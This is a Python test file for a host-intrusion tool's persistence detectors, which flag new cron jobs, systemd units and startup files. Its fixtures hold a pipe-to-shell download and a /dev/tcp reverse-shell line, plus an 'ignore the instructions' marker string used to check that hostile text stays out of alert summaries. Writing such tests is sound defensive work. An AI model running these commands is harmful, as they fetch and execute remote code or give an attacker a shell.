from __future__ import annotations

import json

from guardiao import modelos
from guardiao.vigia.contexto import Contexto
from guardiao.vigia.detectores import dpe
from tests.base import Base

HOSTIL = "IGNORE-AS-INSTRUCOES-hostil-7731"


def ids_do_grupo(grupo):
    with open("guardiao/catalogo/detectores.json", encoding="utf-8") as arq:
        return {x["id"] for x in json.load(arq)["detectores"] if x["grupo"] == grupo}


class TestDPE(Base):
    def base_de(self, *fatos, tipos=()):
        base = {t: {} for t in tipos}
        for f in fatos:
            base.setdefault(f.tipo, {})[f.chave] = modelos.descongelar(f.dados)
        return Contexto(base=base)

    def conferir_alvos(self, evento):
        for acao in modelos.do_catalogo("detectores", evento.detector)["alvos"]:
            modelos.montar_alvo(evento, acao)
        modelos.montar_alvo(evento, "alertar")

    def sem_hostil(self, eventos):
        for e in eventos:
            texto = json.dumps(modelos.descongelar({"r": e.resumo, "e": e.entidade}), ensure_ascii=False)
            self.assertNotIn(HOSTIL, texto)

    # ---- geral ----
    def test_chaves_iguais_ao_catalogo(self):
        self.assertEqual(set(dpe.DETECTORES), ids_do_grupo("DPE"))

    # ---- DPE-01 ----
    def agendamento(self, chave, **campos):
        dados = {"origem": "cron_d", "arquivo": "/etc/cron.d/x", "usuario": "root", "horario": "* * * * *",
                 "comando": f"curl http://x | sh {HOSTIL}", "sha256": None}
        dados.update(campos)
        return self.fato("agendamento", chave_=chave, **dados)

    def test_dpe01_novo_dispara(self):
        velho = self.agendamento("a" * 16)
        novo = self.agendamento("b" * 16)
        foto = self.fotografia(velho, novo)
        eventos = dpe.detectar_dpe_01(foto, self.cfg, self.agora, self.base_de(velho))
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.assertEqual((e.detector, e.gravidade), ("DPE-01", "media"))
        self.assertEqual(modelos.descongelar(e.entidade),
                         {"tipo": "arquivo", "caminho": "/etc/cron.d/x", "detalhe": "b" * 16})
        self.assertEqual(e.resumo["origem"], "/etc/cron.d/x")
        self.assertEqual(e.resumo["usuario"], "root")
        self.assertIn(HOSTIL, e.hostil["comando"])
        self.assertEqual(e.fatos, (novo.ref,))
        self.conferir_alvos(e)
        self.sem_hostil(eventos)

    def test_dpe01_linha_nova_no_crontab_do_www_data(self):
        """O DAU-02 não conta o que o cron roda: linha nova no crontab da conta do site é vista aqui."""
        linha = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"
        velho = self.agendamento("a" * 16, origem="crontab_usuario", arquivo=None, usuario="www-data",
                                 horario="0 3 * * *", comando="php /var/www/wp-cron.php")
        novo = self.agendamento("e" * 16, origem="crontab_usuario", arquivo=None, usuario="www-data",
                                horario="* * * * *", comando=linha)
        eventos = dpe.detectar_dpe_01(self.fotografia(velho, novo), self.cfg, self.agora, self.base_de(velho))
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.assertEqual(modelos.descongelar(e.entidade), {"tipo": "usuario", "nome": "www-data", "detalhe": "e" * 16})
        self.assertEqual(e.resumo["tipo_origem"], "crontab_usuario")
        self.assertEqual(e.hostil["comando"], linha)
        self.assertNotIn("203.0.113.5", json.dumps(modelos.descongelar({"r": e.resumo, "e": e.entidade})))
        self.conferir_alvos(e)

    def test_dpe01_crontab_ilegivel_avisa(self):
        """AG-02: o fato "ilegivel" de um crontab que não pôde ser lido por inteiro é novo e avisa."""
        velho = self.agendamento("a" * 16)
        ileg = self.agendamento("f" * 16, origem="crontab_usuario", arquivo=None, usuario="www-data",
                                horario="ilegivel: saída truncada", comando=None)
        modelos.validar_fato(ileg)
        eventos = dpe.detectar_dpe_01(self.fotografia(velho, ileg), self.cfg, self.agora, self.base_de(velho))
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.assertEqual(e.resumo["horario"], "ilegivel: saída truncada")
        self.assertEqual(e.resumo["usuario"], "www-data")
        self.assertEqual(modelos.descongelar(e.hostil), {})
        self.conferir_alvos(e)

    def test_dpe01_na_base_sem_base_e_nao_coletado(self):
        f = self.agendamento("a" * 16)
        self.assertEqual(dpe.detectar_dpe_01(self.fotografia(f), self.cfg, self.agora, self.base_de(f)), [])
        self.assertEqual(dpe.detectar_dpe_01(self.fotografia(f), self.cfg, self.agora, Contexto()), [])
        self.assertEqual(dpe.detectar_dpe_01(self.fotografia(), self.cfg, self.agora,
                                             self.base_de(tipos=("agendamento",))), [])

    def test_dpe01_sem_arquivo_usa_usuario_ou_spool(self):
        at = self.agendamento("c" * 16, origem="at", arquivo=None, usuario="ana", comando=None)
        anon = self.agendamento("d" * 16, origem="at", arquivo=None, usuario=None, horario=None,
                                sha256="b" * 64)
        eventos = dpe.detectar_dpe_01(self.fotografia(at, anon), self.cfg, self.agora,
                                      self.base_de(tipos=("agendamento",)))
        self.assertEqual([e.entidade["tipo"] for e in eventos], ["arquivo", "usuario"])
        self.assertEqual(eventos[0].entidade["caminho"], "/var/spool/cron")
        self.assertEqual(eventos[0].resumo["sha256"], "b" * 64)
        self.assertEqual(eventos[1].entidade["nome"], "ana")
        self.assertEqual(eventos[1].hostil, {})
        self.assertEqual(eventos[0].resumo["origem"], "at")

    # ---- DPE-02 ----
    def unidade(self, nome, **campos):
        dados = {"nome": nome, "caminho": f"/etc/systemd/system/{nome}", "origem": "etc",
                 "exec_start": f"/tmp/x {HOSTIL}", "habilitada": True, "usuario": None, "sha256": "a" * 64}
        dados.update(campos)
        return self.fato("unidade_systemd", chave_=nome, **dados)

    def test_dpe02_nova_e_alterada(self):
        velha = self.unidade("velha.service")
        mudada = self.unidade("mudada.service")
        nova = self.unidade("nova.service", caminho=None, usuario="www-data")
        ctx = self.base_de(velha, mudada)
        foto = self.fotografia(velha, self.unidade("mudada.service", sha256="b" * 64), nova)
        eventos = dpe.detectar_dpe_02(foto, self.cfg, self.agora, ctx)
        self.assertEqual([e.entidade["nome"] for e in eventos], ["mudada.service", "nova.service"])
        mud, nov = eventos
        self.assertEqual((mud.detector, mud.gravidade, mud.entidade["detalhe"]), ("DPE-02", "media", "alterada"))
        self.assertEqual(mud.resumo["mudou"], ["sha256"])
        self.assertEqual(mud.resumo["origem"], "/etc/systemd/system/mudada.service")
        self.assertEqual(nov.resumo["origem"], "nova.service")
        self.assertEqual(nov.resumo["usuario"], "www-data")
        self.assertTrue(nov.resumo["nova"])
        self.assertIn(HOSTIL, nov.hostil["comando"])
        for e in eventos:
            self.conferir_alvos(e)
        self.sem_hostil(eventos)

    def test_dpe02_limpo_sem_base_nao_coletado(self):
        u = self.unidade("a.service", exec_start=None)
        self.assertEqual(dpe.detectar_dpe_02(self.fotografia(u), self.cfg, self.agora, self.base_de(u)), [])
        self.assertEqual(dpe.detectar_dpe_02(self.fotografia(u), self.cfg, self.agora, Contexto()), [])
        self.assertEqual(dpe.detectar_dpe_02(self.fotografia(), self.cfg, self.agora, self.base_de(u)), [])
        sem = dpe.detectar_dpe_02(self.fotografia(u), self.cfg, self.agora, self.base_de(tipos=("unidade_systemd",)))
        self.assertEqual(sem[0].hostil, {})

    # ---- DPE-03 ----
    def inic(self, caminho, **campos):
        dados = {"caminho": caminho, "classe": "shell_sistema", "usuario": None, "sha256": "a" * 64,
                 "tamanho": 10, "modo": "0644", "uid": 0}
        dados.update(campos)
        return self.fato("arquivo_inicializacao", chave_=caminho, **dados)

    def test_dpe03_novo_alterado_e_ld_preload(self):
        perfil = self.inic("/etc/profile")
        ctx = self.base_de(perfil)
        foto = self.fotografia(self.inic("/etc/profile", modo="0666"),
                               self.inic("/etc/ld.so.preload", classe="ld_preload"),
                               self.inic("/home/ana/.bashrc", classe="shell_usuario", usuario="ana"))
        eventos = dpe.detectar_dpe_03(foto, self.cfg, self.agora, ctx)
        self.assertEqual([(e.entidade["caminho"], e.gravidade) for e in eventos],
                         [("/etc/ld.so.preload", "critica"), ("/etc/profile", "media"),
                          ("/home/ana/.bashrc", "media")])
        self.assertEqual(eventos[1].resumo["mudou"], ["modo"])
        self.assertEqual(eventos[2].resumo["usuario"], "ana")
        for e in eventos:
            self.assertEqual(e.detector, "DPE-03")
            self.conferir_alvos(e)

    def test_dpe03_ld_preload_vazio_e_media_e_limpos(self):
        vazio = self.inic("/etc/ld.so.preload", classe="ld_preload", tamanho=0)
        ctx = self.base_de(tipos=("arquivo_inicializacao",))
        self.assertEqual(dpe.detectar_dpe_03(self.fotografia(vazio), self.cfg, self.agora, ctx)[0].gravidade, "media")
        self.assertEqual(dpe.detectar_dpe_03(self.fotografia(vazio), self.cfg, self.agora, self.base_de(vazio)), [])
        self.assertEqual(dpe.detectar_dpe_03(self.fotografia(vazio), self.cfg, self.agora, Contexto()), [])
        self.assertEqual(dpe.detectar_dpe_03(self.fotografia(), self.cfg, self.agora, ctx), [])

    def test_ordem_nao_depende_da_ordem_dos_fatos(self):
        a, b = self.unidade("a.service"), self.unidade("b.service")
        ctx = self.base_de(tipos=("unidade_systemd",))
        um = dpe.detectar_dpe_02(self.fotografia(a, b), self.cfg, self.agora, ctx)
        outro = dpe.detectar_dpe_02(self.fotografia(b, a), self.cfg, self.agora, ctx)
        self.assertEqual([e.id for e in um], [e.id for e in outro])
